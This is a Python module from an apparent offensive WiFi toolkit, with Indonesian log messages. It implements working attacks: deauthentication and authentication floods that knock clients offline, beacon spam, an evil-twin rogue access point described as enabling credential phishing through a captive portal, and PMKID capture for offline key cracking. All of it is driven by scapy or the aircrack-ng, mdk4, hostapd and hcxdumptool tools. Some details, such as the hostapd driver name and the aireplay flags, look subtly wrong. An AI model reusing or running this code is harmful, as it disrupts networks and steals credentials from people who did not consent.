"""
attacks.py - Offensive WiFi attack vectors.

Implements:
    - deauth_attack()      : force client disconnection (802.11 deauth frames)
    - beacon_flood()       : spam fake BSSIDs to clutter the air
    - evil_twin()          : rogue access point with captive portal hooks
    - pmkid_attack()       : capture PMKID (no client required)
    - auth_dos()           : authentication flood / association storm

Uses scapy for raw frame injection when available; otherwise shells out to
aircrack-ng suite tools (aireplay-ng, mdk4, etc.).
"""

import shutil
import subprocess
import time
from typing import Optional

from . import utils
from .scanner import Network


# ---------------------------------------------------------------------------
# Deauthentication attack
# ---------------------------------------------------------------------------
def deauth_attack(target: Network, duration: int = 30, interface: str = "wlan0",
                  clients: Optional[list] = None, packets_per_sec: int = 32,
                  method: str = "auto") -> dict:
    """
    Send 802.11 deauthentication frames to disconnect clients.

    Args:
        target:          target Network
        duration:        attack duration in seconds
        interface:       wireless interface (monitor mode recommended)
        clients:         specific client MACs (None = broadcast to all)
        packets_per_sec: deauth frames per second
        method:          'scapy', 'aireplay', or 'auto'
    """
    utils.log(f"Serangan deauth ke {target.ssid} ({target.bssid}) selama {duration}s", "attack", "DEAUTH")
    if not utils.require_root("Serangan deauth", "DEAUTH"):
        return {"tool": "none", "frames_sent": 0, "target": target.ssid,
                "error": "butuh akses root — jalankan dengan sudo"}

    method = _resolve_method(method, "aireplay-ng", "scapy")

    if method == "aireplay":
        return _deauth_aireplay(target, duration, interface, clients, packets_per_sec)
    return _deauth_scapy(target, duration, interface, clients, packets_per_sec)


def _deauth_scapy(target: Network, duration: int, interface: str,
                  clients: Optional[list], rate: int) -> dict:
    try:
        from scapy.all import (RadioTap, Dot11, Dot11Deauth, send,
                               Dot11Auth, Dot11AssocReq)
        from scapy.dot11.utils import dot11_remove_fcs
    except ImportError:
        utils.log("scapy tidak tersedia; pakai aireplay-ng.", "warn", "DEAUTH")
        return _deauth_aireplay(target, duration, interface, clients, rate)

    bssid = target.bssid
    dsts = clients if clients else ["ff:ff:ff:ff:ff:ff"]
    sent = 0
    end = time.time() + duration

    utils.log(f"Mengirim frame deauth (broadcast + {len(dsts)} klien)...", "attack", "DEAUTH")
    while time.time() < end:
        pkt = (
            RadioTap() /
            Dot11(addr1=dsts[0], addr2=bssid, addr3=bssid) /
            Dot11Deauth(reason=7)  # reason 7 = class 2 frame received from nonauth STA
        )
        try:
            send(pkt, iface=interface, verbose=0)
            sent += 1
        except Exception as e:
            utils.log(f"Gagal mengirim: {e}", "error", "DEAUTH")
            break
        time.sleep(1.0 / max(rate, 1))

    utils.log(f"Terkirim {sent} frame deauth.", "ok", "DEAUTH")
    return {"tool": "scapy", "frames_sent": sent, "target": target.ssid}


def _deauth_aireplay(target: Network, duration: int, interface: str,
                     clients: Optional[list], rate: int) -> dict:
    if not utils.find_tool("aireplay-ng"):
        utils.log("aireplay-ng tidak ditemukan. Pasang paket aircrack-ng.", "error", "DEAUTH")
        return {"tool": "none", "frames_sent": 0, "target": target.ssid, "error": "alat tidak ditemukan"}

    cmd = ["aireplay-ng", "--deauth", "0",  # 0 = infinite until Ctrl+C
           "-a", target.bssid, "-D", interface]
    if clients:
        for c in clients:
            cmd += ["-c", c]

    utils.log(f"Menjalankan: {' '.join(cmd)}", "info", "DEAUTH")
    try:
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        # Let it run for `duration` seconds then terminate
        time.sleep(duration)
        proc.terminate()
        out = proc.communicate(timeout=5)[0] or ""
        frames = out.count("802.11 Deauth")
        utils.log(f"aireplay-ng berjalan {duration}s (~{frames} event deauth tercatat).", "ok", "DEAUTH")
        return {"tool": "aireplay-ng", "frames_sent": frames, "target": target.ssid, "log": out}
    except Exception as e:
        utils.log(f"Error aireplay-ng: {e}", "error", "DEAUTH")
        return {"tool": "aireplay-ng", "frames_sent": 0, "target": target.ssid, "error": str(e)}


# ---------------------------------------------------------------------------
# Beacon flood (fake networks)
# ---------------------------------------------------------------------------
def beacon_flood(interface: str = "wlan0", count: int = 64, duration: int = 30,
                 method: str = "auto") -> dict:
    """
    Spam a large number of fake BSSIDs to clutter the spectrum.

    Uses mdk4 (beacon flood) or scapy if available.
    """
    utils.log(f"Banjir beacon: {count} AP palsu selama {duration}s", "attack", "BEACON")
    if not utils.require_root("Banjir beacon", "BEACON"):
        return {"tool": "none", "aps": 0,
                "error": "butuh akses root — jalankan dengan sudo"}

    method = _resolve_method(method, "mdk4", "scapy")

    if method == "mdk4":
        return _beacon_mdk4(interface, count, duration)
    return _beacon_scapy(interface, count, duration)


def _beacon_mdk4(interface: str, count: int, duration: int) -> dict:
    if not utils.find_tool("mdk4"):
        utils.log("mdk4 tidak ditemukan; pakai banjir beacon scapy.", "warn", "BEACON")
        return _beacon_scapy(interface, count, duration)

    cmd = ["mdk4", interface, "b", "-c", str(count), "-m", "60"]
    utils.log(f"Menjalankan: {' '.join(cmd)}", "info", "BEACON")
    try:
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        time.sleep(duration)
        proc.terminate()
        return {"tool": "mdk4", "aps": count, "duration": duration}
    except Exception as e:
        utils.log(f"Error mdk4: {e}", "error", "BEACON")
        return {"tool": "mdk4", "error": str(e)}


def _beacon_scapy(interface: str, count: int, duration: int) -> dict:
    try:
        from scapy.all import (RadioTap, Dot11, Dot11Beacon, Dot11Elt, send)
    except ImportError:
        utils.log("mdk4 maupun scapy tidak tersedia untuk banjir beacon.", "error", "BEACON")
        return {"tool": "none", "error": "backend tidak tersedia"}

    sent = 0
    end = time.time() + duration
    while time.time() < end:
        for _ in range(min(count, 16)):  # batch to avoid flooding CPU
            ssid = utils.random_ssid(10)
            mac = utils.random_mac()
            pkt = (
                RadioTap() /
                Dot11(addr1="ff:ff:ff:ff:ff:ff", addr2=mac, addr3=mac) /
                Dot11Beacon(cap="ESS+privacy") /
                Dot11Elt(ID="SSID", info=ssid) /
                Dot11Elt(ID="Rates", info=b"\x82\x84\x8b\x96") /
                Dot11Elt(ID="DSset", info=bytes([6]))
            )
            try:
                send(pkt, iface=interface, verbose=0)
                sent += 1
            except Exception:
                pass
        time.sleep(0.05)

    utils.log(f"Terkirim {sent} frame beacon ({count} SSID unik bergiliran).", "ok", "BEACON")
    return {"tool": "scapy", "frames_sent": sent, "aps": count}


# ---------------------------------------------------------------------------
# Evil Twin / Rogue AP
# ---------------------------------------------------------------------------
def evil_twin(interface: str = "wlan0", ssid: Optional[str] = None,
              channel: int = 6, security: str = "WPA2",
              captive_portal: bool = False, duration: int = 60) -> dict:
    """
    Spin up a rogue access point (evil twin).

    Uses hostapd if available; otherwise scapy-based minimal AP emulation.
    Optionally launches a captive portal (Flask) to phish credentials.
    """
    ssid = ssid or "HackWiFi_Free_WiFi"
    utils.log(f"Evil twin '{ssid}' di kanal {channel} ({security})", "attack", "TWIN")
    if not utils.require_root("Evil twin", "TWIN"):
        return {"tool": "none", "ssid": ssid,
                "error": "butuh akses root — jalankan dengan sudo"}

    if utils.find_tool("hostapd"):
        return _evil_twin_hostapd(interface, ssid, channel, security, captive_portal, duration)
    return _evil_twin_scapy(interface, ssid, channel, security, captive_portal, duration)


def _evil_twin_hostapd(interface: str, ssid: str, channel: int, security: str,
                       captive_portal: bool, duration: int) -> dict:
    import tempfile, os
    conf = f"""
interface={interface}
driver=nlfw
ssid={ssid}
channel={channel}
hw_mode=g
auth_algs=1
wpa={2 if security.startswith('WPA2') else 1}
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP CCMP
"""
    if security.upper().startswith("WPA3") or security.upper() == "OWE":
        conf += "ieee80211w=1\n"

    with tempfile.NamedTemporaryFile("w", suffix=".conf", delete=False) as f:
        f.write(conf)
        conf_path = f.name

    utils.log(f"Konfigurasi hostapd ditulis ke {conf_path}", "info", "TWIN")
    if captive_portal:
        utils.log("Captive portal aktif. Jalankan web server di port 80 untuk phishing.", "info", "TWIN")

    try:
        proc = subprocess.Popen(["hostapd", conf_path],
                                stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        time.sleep(duration)
        proc.terminate()
        out = proc.communicate(timeout=5)[0] or ""
        utils.log(f"Evil twin berjalan selama {duration}s.", "ok", "TWIN")
        return {"tool": "hostapd", "ssid": ssid, "config": conf, "log": out}
    except Exception as e:
        utils.log(f"Error hostapd: {e}", "error", "TWIN")
        return {"tool": "hostapd", "error": str(e)}
    finally:
        try:
            os.unlink(conf_path)
        except OSError:
            pass


def _evil_twin_scapy(interface: str, ssid: str, channel: int, security: str,
                     captive_portal: bool, duration: int) -> dict:
    try:
        from scapy.all import (RadioTap, Dot11, Dot11Beacon, Dot11Elt, Dot11ProbeResp, send)
    except ImportError:
        utils.log("hostapd & scapy sama-sama tidak tersedia untuk evil twin.", "error", "TWIN")
        return {"tool": "none", "error": "backend tidak tersedia"}

    utils.log(f"Menyiarkan beacon untuk '{ssid}' (scapy). Aktifkan mode monitor dulu.", "warn", "TWIN")
    mac = utils.random_mac()
    end = time.time() + duration
    sent = 0
    while time.time() < end:
        beacon = (
            RadioTap() /
            Dot11(addr1="ff:ff:ff:ff:ff:ff", addr2=mac, addr3=mac) /
            Dot11Beacon(cap="ESS+privacy") /
            Dot11Elt(ID="SSID", info=ssid) /
            Dot11Elt(ID="Rates", info=b"\x82\x84\x8b\x96") /
            Dot11Elt(ID="DSset", info=bytes([channel]))
        )
        try:
            send(beacon, iface=interface, verbose=0)
            sent += 1
        except Exception:
            break
        time.sleep(0.1)

    utils.log(f"Beacon evil twin terkirim {sent} kali.", "ok", "TWIN")
    return {"tool": "scapy", "ssid": ssid, "frames_sent": sent}


# ---------------------------------------------------------------------------
# PMKID attack (capture PMKID without needing a connected client)
# ---------------------------------------------------------------------------
def pmkid_attack(target: Network, interface: str = "wlan0",
                 duration: int = 60, method: str = "auto") -> dict:
    """
    Capture the PMKID from an EAPOL RSNIE in an association request.
    PMKID attack works even if no client is connected (unlike 4-way handshake).

    Uses hcxdumptool or airodump-ng + PMKID extraction.
    """
    utils.log(f"Serangan PMKID ke {target.ssid} ({target.bssid})", "attack", "PMKID")
    if not utils.require_root("Serangan PMKID", "PMKID"):
        return {"tool": "none", "target": target.ssid,
                "error": "butuh akses root — jalankan dengan sudo"}

    method = _resolve_method(method, "hcxdumptool", "airodump-ng")

    if method == "hcxdumptool":
        return _pmkid_hcxdump(target, interface, duration)
    return _pmkid_airodump(target, interface, duration)


def _pmkid_hcxdump(target: Network, interface: str, duration: int) -> dict:
    if not utils.find_tool("hcxdumptool"):
        utils.log("hcxdumptool tidak ditemukan; pakai airodump-ng.", "warn", "PMKID")
        return _pmkid_airodump(target, interface, duration)

    out_file = f"pmkid_{utils.now_stamp()}"
    cmd = ["hcxdumptool", "-i", interface, "--enable_status=1",
           "-o", f"{out_file}.pcapng", "--filterlist=ap",
           "--filtermode=2"]
    utils.log(f"Menjalankan: {' '.join(cmd)}", "info", "PMKID")
    try:
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        time.sleep(duration)
        proc.terminate()
        proc.communicate(timeout=5)
        utils.log(f"Tangkapan PMKID disimpan ke {out_file}.pcapng", "ok", "PMKID")
        return {"tool": "hcxdumptool", "output": f"{out_file}.pcapng", "target": target.ssid}
    except Exception as e:
        utils.log(f"Error hcxdumptool: {e}", "error", "PMKID")
        return {"tool": "hcxdumptool", "error": str(e)}


def _pmkid_airodump(target: Network, interface: str, duration: int) -> dict:
    if not utils.find_tool("airodump-ng"):
        utils.log("hcxdumptool maupun airodump-ng tidak ditemukan untuk PMKID.", "error", "PMKID")
        return {"tool": "none", "error": "backend tidak tersedia"}

    out_file = f"pmkid_{utils.now_stamp()}"
    cmd = ["airodump-ng", "--bssid", target.bssid, "-w", out_file,
           "-c", str(target.channel or 6), interface]
    utils.log(f"Menjalankan: {' '.join(cmd)}", "info", "PMKID")
    try:
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        time.sleep(duration)
        proc.terminate()
        proc.communicate(timeout=5)
        utils.log(f"Tangkapan disimpan ke {out_file}*.csv / *.cap", "ok", "PMKID")
        return {"tool": "airodump-ng", "output": out_file, "target": target.ssid}
    except Exception as e:
        utils.log(f"Error airodump: {e}", "error", "PMKID")
        return {"tool": "airodump-ng", "error": str(e)}


# ---------------------------------------------------------------------------
# Auth / Association DoS
# ---------------------------------------------------------------------------
def auth_dos(target: Network, interface: str = "wlan0", duration: int = 30) -> dict:
    """
    Authentication flood: spam auth requests to exhaust AP association table.
    """
    utils.log(f"Auth DoS ke {target.ssid}", "attack", "AUTHDOS")
    if not utils.require_root("Auth DoS", "AUTHDOS"):
        return {"tool": "none", "target": target.ssid,
                "error": "butuh akses root — jalankan dengan sudo"}

    if utils.find_tool("mdk4"):
        cmd = ["mdk4", interface, "t", "-b", target.bssid]
        utils.log(f"Menjalankan: {' '.join(cmd)}", "info", "AUTHDOS")
        try:
            proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
            time.sleep(duration)
            proc.terminate()
            return {"tool": "mdk4", "target": target.ssid}
        except Exception as e:
            utils.log(f"Error auth DoS mdk4: {e}", "error", "AUTHDOS")
            return {"tool": "mdk4", "error": str(e)}

    # scapy fallback
    try:
        from scapy.all import RadioTap, Dot11, Dot11Auth, send
    except ImportError:
        utils.log("mdk4 & scapy tidak tersedia untuk auth DoS.", "error", "AUTHDOS")
        return {"tool": "none", "error": "backend tidak tersedia"}

    sent = 0
    end = time.time() + duration
    mac = utils.random_mac()
    while time.time() < end:
        pkt = (RadioTap() / Dot11(addr1=target.bssid, addr2=mac, addr3=target.bssid) /
               Dot11Auth(algo=0, seqnum=1, status=0))
        try:
            send(pkt, iface=interface, verbose=0)
            sent += 1
        except Exception:
            break
        time.sleep(0.02)
        mac = utils.random_mac()

    utils.log(f"Terkirim {sent} frame auth.", "ok", "AUTHDOS")
    return {"tool": "scapy", "frames_sent": sent, "target": target.ssid}


# ---------------------------------------------------------------------------
# Helper
# ---------------------------------------------------------------------------
def _resolve_method(requested: str, preferred_tool: str, fallback: str) -> str:
    """Resolve 'auto' method to an available backend."""
    aliases = {"aireplay-ng": "aireplay", "airodump-ng": "airodump"}
    if requested in ("scapy", "aireplay", "mdk4", "hcxdumptool", "airodump-ng", "hostapd"):
        if requested == "scapy":
            try:
                import scapy.all  # noqa
                return "scapy"
            except ImportError:
                pass
        elif utils.find_tool(requested):
            return aliases.get(requested, requested)
    if utils.find_tool(preferred_tool):
        return aliases.get(preferred_tool, preferred_tool)
    if fallback == "scapy":
        try:
            import scapy.all  # noqa
            return "scapy"
        except ImportError:
            pass
    return aliases.get(fallback, fallback)